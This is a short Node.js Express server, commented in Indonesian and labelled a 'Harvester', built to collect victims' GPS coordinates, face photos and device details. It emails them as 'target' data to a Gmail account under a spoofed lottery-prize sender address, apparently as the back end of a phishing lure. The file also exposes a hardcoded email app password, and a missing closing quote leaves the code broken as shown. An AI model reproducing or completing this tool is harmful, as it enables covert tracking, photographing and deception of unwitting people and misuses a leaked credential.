const express = require('express');
const nodemailer = require('nodemailer');
const bodyParser = require('body-parser');
const cors = require('cors');

const app = express();
app.use(cors());
app.use(bodyParser.json({ limit: '50mb' })); // Limit gede buat nampung foto

// Konfigurasi SMTP (Gunakan App Password Gmail)
const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: {
        user: 'smartsjo2@gmail.com', 
        pass: 'onez gjsa nbck hrno // Password Aplikasi dari Google
    }
});

app.post('/receive', (req, res) => {
    const { lat, lng, image, agent } = req.body;

    // Decode Base64 foto
    const base64Data = image.replace(/^data:image\/jpeg;base64,/, "");

    const mailOptions = {
        from: '"System Logs" <alert@undian-berhadiah.co.id>',
        to: 'smartsjo2@gmail.com',
        subject: '⚠️ DATA TARGET TERDETEKSI: ' + lat + ',' + lng,
        text: `Target Info:\n\nGPS: https://www.google.com/maps?q=${lat},${lng}\nDevice: ${agent}\nTime: ${new Date().toLocaleString()}`,
        attachments: [
            {
                filename: 'target_face.jpg',
                content: base64Data,
                encoding: 'base64'
            }
        ]
    };

    transporter.sendMail(mailOptions, (error, info) => {
        if (error) {
            console.log(error);
            return res.status(500).send("Gagal kirim.");
        }
        console.log('Data terkirim ke email: ' + info.response);
        res.status(200).send("Verified.");
    });
});

app.listen(3000, () => console.log('Harvester aktif di port 3000... 🚀'));